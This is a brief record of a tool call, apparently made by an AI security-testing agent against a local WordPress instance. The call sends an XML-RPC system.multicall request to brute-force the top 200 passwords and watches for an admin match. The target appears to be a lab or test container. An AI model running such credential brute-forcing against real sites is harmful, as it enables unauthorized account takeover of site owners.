# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, 使用完整XML文件发送system.multicall批量爆破top200密码","directly_call_identifier":"xmlrpc_multicall_brute_top200","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"url\": \"http://127.0.0.1:32798/xmlrpc.php\", \"method\": \"POST\", \"headers\": \"Content-Type: text/xml\", \"timeout\": 30, \"redirect-times\": 0, \"keyword\": \"isAdmin\", \"regexp-match\": \"isAdmin|\u003cname\u003eblogid\u003c/name\u003e\", \"show-request\": \"no\"}","next_movements":[{"id":"xmlrpc_brute_top200","op":"doing"}]}
```

